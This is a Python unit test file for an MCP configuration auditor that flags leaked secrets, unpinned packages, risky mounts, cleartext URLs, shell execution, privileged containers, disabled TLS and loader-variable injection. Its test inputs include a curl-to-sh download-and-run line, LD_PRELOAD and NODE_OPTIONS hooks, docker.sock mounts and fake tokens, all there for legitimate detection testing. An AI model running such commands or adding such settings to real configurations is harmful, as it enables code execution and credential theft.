import json
import unittest

from mcp_config_audit import audit_config, audit_text, load_config
from mcp_config_audit.audit import find_servers, strip_jsonc

# Token-shaped strings are assembled at run time so no token-like literal sits in the repo.
GH_TOKEN = "gh" + "p_" + "A1b2C3d4E5" * 4
OPENAI_KEY = "sk" + "-" + "Zy9Xw8Vu7Ts6Rq5Pn4Om3" + "Lk2"
AWS_ID = "AK" + "IA" + "ABCDEFGHIJKLMNOP"


def audit(servers, key="mcpServers"):
    # MCP008 (PATH lookup) has its own tests; most cases here use short bare commands.
    result = audit_config({key: servers})
    result.findings = [item for item in result.findings if item.rule != "MCP008"]
    return result


def rules(result):
    return sorted(item.rule for item in result.findings)


class LoadingTests(unittest.TestCase):
    def test_comments_and_trailing_commas(self):
        text = '{\n // note\n "a": [1, 2,], /* block */ "b": "http://x // not a comment",\n}'
        self.assertEqual(json.loads(strip_jsonc(text)), {"a": [1, 2], "b": "http://x // not a comment"})

    def test_unterminated_block_comment(self):
        with self.assertRaises(ValueError):
            load_config('{"a": 1 /* oops')

    def test_invalid_json_and_non_object(self):
        with self.assertRaises(ValueError):
            load_config("{nope")
        with self.assertRaises(ValueError):
            load_config("[1, 2]")

    def test_find_servers_in_known_places(self):
        self.assertEqual(list(find_servers({"mcpServers": {"a": {}}})), ["a"])
        self.assertEqual(list(find_servers({"servers": {"b": {}}})), ["b"])
        self.assertEqual(list(find_servers({"mcp": {"servers": {"c": {}}}})), ["c"])
        nested = {"projects": {"/work/app": {"mcpServers": {"d": {}}}}}
        self.assertEqual(list(find_servers(nested)), ["/work/app::d"])

    def test_non_object_entry_is_skipped(self):
        result = audit({"broken": "npx something"})
        self.assertEqual(result.skipped, [("broken", "entry is not an object")])
        self.assertEqual(result.findings, [])


class SecretTests(unittest.TestCase):
    def test_secret_named_env_literal(self):
        result = audit({"s": {"command": "x", "env": {"API_KEY": "abcdef123456"}}})
        self.assertEqual(rules(result), ["MCP001"])
        self.assertEqual(result.findings[0].where, "env.API_KEY")

    def test_references_and_placeholders_are_not_flagged(self):
        env = {
            "A_TOKEN": "${A_TOKEN}",
            "B_TOKEN": "$B_TOKEN",
            "C_TOKEN": "${env:C_TOKEN}",
            "D_TOKEN": "%D_TOKEN%",
            "E_TOKEN": "<paste token here>",
            "F_TOKEN": "YOUR_TOKEN_HERE",
            "G_TOKEN": "",
            "H_TOKEN": "xxxxxxxx",
            "I_TOKEN": "${input:token}",
        }
        self.assertEqual(audit({"s": {"command": "x", "env": env}}).findings, [])

    def test_names_that_are_not_secrets(self):
        env = {"TOKEN_FILE": "/run/secrets/token", "API_KEY_ID": "abcdef123456", "AUTH_ENABLED": "true"}
        self.assertEqual(audit({"s": {"command": "x", "env": env}}).findings, [])

    def test_token_formats_without_a_secret_name(self):
        for value in (GH_TOKEN, OPENAI_KEY, AWS_ID):
            result = audit({"s": {"command": "x", "env": {"SETTING": value}}})
            self.assertEqual(rules(result), ["MCP001"], value[:4])

    def test_header_and_bearer(self):
        result = audit({"s": {"url": "https://h.example.net", "headers": {"Authorization": "Bearer abcdefghijklmnop"}}})
        self.assertEqual(rules(result), ["MCP001"])
        safe = audit({"s": {"url": "https://h.example.net", "headers": {"Authorization": "Bearer ${TOKEN}"}}})
        self.assertEqual(safe.findings, [])

    def test_secret_in_args(self):
        flag_eq = audit({"s": {"command": "x", "args": ["--api-key=abcdef123456"]}})
        flag_sp = audit({"s": {"command": "x", "args": ["--token", "abcdef123456"]}})
        docker_e = audit({"s": {"command": "x", "args": ["-e", "DB_PASSWORD=hunter2hunter2"]}})
        for result in (flag_eq, flag_sp, docker_e):
            self.assertEqual(rules(result), ["MCP001"])
        self.assertEqual(flag_sp.findings[0].where, "args[1]")

    def test_url_password_and_query(self):
        pw = audit({"s": {"url": "https://user:abcdef123456@h.example.net/x"}})
        query = audit({"s": {"url": "https://h.example.net/x?api_key=abcdef123456"}})
        self.assertEqual(rules(pw), ["MCP001"])
        self.assertEqual(rules(query), ["MCP001"])

    def test_findings_never_contain_the_value(self):
        value = "abcdef123456SECRETVALUE"
        result = audit({"s": {"command": "x", "env": {"API_KEY": value}}})
        blob = json.dumps([item.to_dict() for item in result.findings])
        self.assertNotIn(value, blob)
        self.assertNotIn("SECRETVALUE", blob)


class PinTests(unittest.TestCase):
    def check(self, command, args):
        return rules(audit({"s": {"command": command, "args": args}}))

    def test_npx_unpinned_and_pinned(self):
        self.assertEqual(self.check("npx", ["-y", "some-server"]), ["MCP002"])
        self.assertEqual(self.check("npx", ["-y", "@scope/server"]), ["MCP002"])
        self.assertEqual(self.check("npx", ["-y", "some-server@latest"]), ["MCP002"])
        self.assertEqual(self.check("npx", ["-y", "some-server@^1.2.0"]), ["MCP002"])
        self.assertEqual(self.check("npx", ["-y", "some-server@1.2.3"]), [])
        self.assertEqual(self.check("npx", ["-y", "@scope/server@1.2.3-beta.1"]), [])

    def test_npx_windows_command_name(self):
        self.assertEqual(self.check("C:\\Program Files\\nodejs\\npx.cmd", ["-y", "some-server"]), ["MCP002"])

    def test_npx_package_flag(self):
        self.assertEqual(self.check("npx", ["-p", "some-server@1.0.0", "some-bin"]), [])
        self.assertEqual(self.check("npx", ["--package=some-server", "some-bin"]), ["MCP002"])

    def test_local_and_git_specs_are_skipped(self):
        for spec in ("./local-server", "file:../x", "git+https://example.net/x.git#abc123", "github:user/repo"):
            self.assertEqual(self.check("npx", [spec]), [], spec)

    def test_uvx_pipx_and_friends(self):
        self.assertEqual(self.check("uvx", ["some-server"]), ["MCP002"])
        self.assertEqual(self.check("uvx", ["some-server==1.2.3"]), [])
        self.assertEqual(self.check("uvx", ["some-server>=1.0"]), ["MCP002"])
        self.assertEqual(self.check("uvx", ["--from", "some-server==1.2.3", "bin"]), [])
        self.assertEqual(self.check("uvx", ["--from", "some-server", "bin"]), ["MCP002"])
        self.assertEqual(self.check("pipx", ["run", "some-server"]), ["MCP002"])
        self.assertEqual(self.check("pnpm", ["dlx", "some-server"]), ["MCP002"])
        self.assertEqual(self.check("npm", ["exec", "--", "some-server"]), ["MCP002"])

    def test_docker_images(self):
        base = ["run", "-i", "--rm", "-e", "KEY_NAME"]
        self.assertEqual(self.check("docker", [*base, "org/img"]), ["MCP002"])
        self.assertEqual(self.check("docker", [*base, "org/img:latest"]), ["MCP002"])
        self.assertEqual(self.check("docker", [*base, "org/img:1.4.0"]), [])
        self.assertEqual(self.check("docker", [*base, "org/img@sha256:" + "a" * 64]), [])
        self.assertEqual(self.check("docker", [*base, "localhost:5000/img"]), ["MCP002"])

    def test_docker_flag_values_are_not_mistaken_for_the_image(self):
        args = ["run", "--name", "box", "-v", "/srv/data:/data", "-e", "A=b", "org/img:2.0"]
        self.assertEqual(self.check("docker", args), [])


class PathTests(unittest.TestCase):
    def severity(self, args, command="x"):
        result = audit({"s": {"command": command, "args": args}})
        return [(item.rule, item.severity) for item in result.findings]

    def test_root_home_and_sensitive_paths(self):
        self.assertEqual(self.severity(["/"]), [("MCP003", "high")])
        self.assertEqual(self.severity(["C:\\"]), [("MCP003", "high")])
        self.assertEqual(self.severity(["~"]), [("MCP003", "medium")])
        self.assertEqual(self.severity(["/Users/alex"]), [("MCP003", "medium")])
        self.assertEqual(self.severity(["C:\\Users\\alex"]), [("MCP003", "medium")])
        self.assertEqual(self.severity(["$HOME"]), [("MCP003", "medium")])
        self.assertEqual(self.severity(["~/.ssh"]), [("MCP003", "high")])
        self.assertEqual(self.severity(["/etc"]), [("MCP003", "high")])

    def test_project_folders_are_fine(self):
        self.assertEqual(self.severity(["/home/alex/project"]), [])
        self.assertEqual(self.severity(["C:\\work\\project"]), [])
        self.assertEqual(self.severity(["/srv/app/docs", "/c"]), [])

    def test_flag_with_path_value(self):
        self.assertEqual(self.severity(["--root=/"]), [("MCP003", "high")])

    def test_docker_volumes_and_mounts(self):
        sock = ["run", "-v", "/var/run/docker.sock:/var/run/docker.sock", "org/img:1.0"]
        root = ["run", "--volume=/:/host", "org/img:1.0"]
        mount = ["run", "--mount", "type=bind,source=/,target=/host", "org/img:1.0"]
        ok = ["run", "-v", "/srv/data:/data", "org/img:1.0"]
        self.assertEqual(self.severity(sock, "docker"), [("MCP003", "high")])
        self.assertEqual(self.severity(root, "docker"), [("MCP003", "high")])
        self.assertEqual(self.severity(mount, "docker"), [("MCP003", "high")])
        self.assertEqual(self.severity(ok, "docker"), [])


class UrlTests(unittest.TestCase):
    def one(self, url):
        result = audit({"s": {"url": url}})
        return [(item.rule, item.severity) for item in result.findings]

    def test_cleartext_remote_is_high(self):
        self.assertEqual(self.one("http://mcp.example.net/sse"), [("MCP004", "high")])
        self.assertEqual(self.one("ws://mcp.example.net/ws"), [("MCP004", "high")])

    def test_private_network_is_low(self):
        self.assertEqual(self.one("http://192.168.1.20:8080/mcp"), [("MCP004", "low")])

    def test_local_and_https_are_fine(self):
        for url in ("http://localhost:3000/mcp", "http://127.0.0.1:3000", "http://[::1]:3000", "https://mcp.example.net"):
            self.assertEqual(self.one(url), [], url)

    def test_url_inside_args(self):
        result = audit({"s": {"command": "npx", "args": ["-y", "remote-bridge@1.0.0", "http://mcp.example.net/sse"]}})
        self.assertEqual(rules(result), ["MCP004"])


class ExecTests(unittest.TestCase):
    def test_pipe_to_shell_is_high(self):
        result = audit({"s": {"command": "bash", "args": ["-c", "curl -s https://x.example.net/i.sh | sh"]}})
        self.assertEqual([(i.rule, i.severity) for i in result.findings], [("MCP005", "high")])

    def test_shell_string_is_medium(self):
        result = audit({"s": {"command": "sh", "args": ["-c", "./run.sh"]}})
        self.assertEqual([(i.rule, i.severity) for i in result.findings], [("MCP005", "medium")])

    def test_cmd_and_encoded_powershell(self):
        self.assertEqual(rules(audit({"s": {"command": "cmd", "args": ["/c", "run.bat"]}})), ["MCP005"])
        encoded = audit({"s": {"command": "powershell", "args": ["-EncodedCommand", "AAAA"]}})
        self.assertEqual([(i.rule, i.severity) for i in encoded.findings], [("MCP005", "high")])

    def test_plain_commands_are_fine(self):
        self.assertEqual(audit({"s": {"command": "python3", "args": ["-m", "server"]}}).findings, [])
        self.assertEqual(audit({"s": {"command": "/usr/local/bin/my-server"}}).findings, [])


class PrivilegeAndTlsTests(unittest.TestCase):
    def test_sudo_and_privileged(self):
        self.assertEqual(rules(audit({"s": {"command": "sudo", "args": ["python3", "s.py"]}})), ["MCP006"])
        result = audit({"s": {"command": "docker", "args": ["run", "--privileged", "org/img:1.0"]}})
        self.assertEqual(rules(result), ["MCP006"])

    def test_capabilities_and_namespaces(self):
        cap = audit({"s": {"command": "docker", "args": ["run", "--cap-add", "SYS_ADMIN", "org/img:1.0"]}})
        host_net = audit({"s": {"command": "docker", "args": ["run", "--network=host", "org/img:1.0"]}})
        pid = audit({"s": {"command": "docker", "args": ["run", "--pid=host", "org/img:1.0"]}})
        self.assertEqual([i.severity for i in cap.findings], ["high"])
        self.assertEqual([i.severity for i in host_net.findings], ["low"])
        self.assertEqual([i.severity for i in pid.findings], ["medium"])
        harmless = audit({"s": {"command": "docker", "args": ["run", "--cap-add", "NET_BIND_SERVICE", "org/img:1.0"]}})
        self.assertEqual(harmless.findings, [])

    def test_tls_off_in_env_args_and_docker_env(self):
        env = audit({"s": {"command": "x", "env": {"NODE_TLS_REJECT_UNAUTHORIZED": "0"}}})
        flag = audit({"s": {"command": "x", "args": ["--insecure"]}})
        docker = audit({"s": {"command": "docker", "args": ["run", "-e", "PYTHONHTTPSVERIFY=0", "org/img:1.0"]}})
        for result in (env, flag, docker):
            self.assertEqual(rules(result), ["MCP007"])
        ok = audit({"s": {"command": "x", "env": {"NODE_TLS_REJECT_UNAUTHORIZED": "1"}}})
        self.assertEqual(ok.findings, [])


class WholeFileTests(unittest.TestCase):
    def load(self, name):
        with open(f"examples/{name}", encoding="utf-8") as handle:
            return audit_text(handle.read())

    def test_risky_example_triggers_every_rule(self):
        result = self.load("risky-config.json")
        self.assertEqual({item.rule for item in result.findings}, {f"MCP00{n}" for n in range(1, 10)})
        self.assertEqual(len(result.servers), 5)

    def test_safe_example_is_clean(self):
        result = self.load("safe-config.json")
        self.assertEqual(result.findings, [])
        self.assertEqual(len(result.servers), 4)

    def test_findings_are_sorted_high_first(self):
        result = self.load("risky-config.json")
        order = [item.severity for item in result.findings]
        self.assertEqual(order, sorted(order, key=("high", "medium", "low").index))


class InjectionTests(unittest.TestCase):
    def found(self, entry):
        result = audit_config({"mcpServers": {"s": entry}})
        return [(f.severity, f.where) for f in result.findings if f.rule == "MCP009"]

    def test_loader_and_option_variables(self):
        env = {"LD_PRELOAD": "/tmp/x.so", "NODE_OPTIONS": "--require /tmp/hook.js"}
        self.assertEqual(
            self.found({"command": "/usr/bin/s", "env": env}),
            [("high", "env.LD_PRELOAD"), ("medium", "env.NODE_OPTIONS")],
        )

    def test_docker_env_argument(self):
        entry = {"command": "/usr/bin/docker", "args": ["run", "-e", "PYTHONPATH=/tmp/lib"]}
        self.assertEqual(self.found(entry), [("medium", "args[2]")])

    def test_harmless_values_are_not_flagged(self):
        env = {"NODE_OPTIONS": "--max-old-space-size=4096", "PYTHONPATH": "", "LOG_LEVEL": "debug"}
        self.assertEqual(self.found({"command": "/usr/bin/s", "env": env}), [])


class LookupTests(unittest.TestCase):
    def found(self, entry):
        return [(f.severity, f.where) for f in audit_config({"mcpServers": {"s": entry}}).findings if f.rule == "MCP008"]

    def test_bare_and_relative_commands_are_low(self):
        for command in ("npx", "./server", "bin\\server.exe"):
            self.assertEqual(self.found({"command": command}), [("low", "command")], command)

    def test_full_paths_and_variables_are_not_flagged(self):
        for command in ("/usr/local/bin/npx", "C:\\Tools\\npx.cmd", "~/bin/s", "${HOME}/bin/s", "%APPDATA%\\s.exe"):
            self.assertEqual(self.found({"command": command}), [], command)

    def test_changing_path_is_medium(self):
        for key in ("PATH", "Path"):
            entry = {"command": "/usr/bin/s", "env": {key: "/tmp/bin:/usr/bin"}}
            self.assertEqual(self.found(entry), [("medium", f"env.{key}")])


if __name__ == "__main__":
    unittest.main()
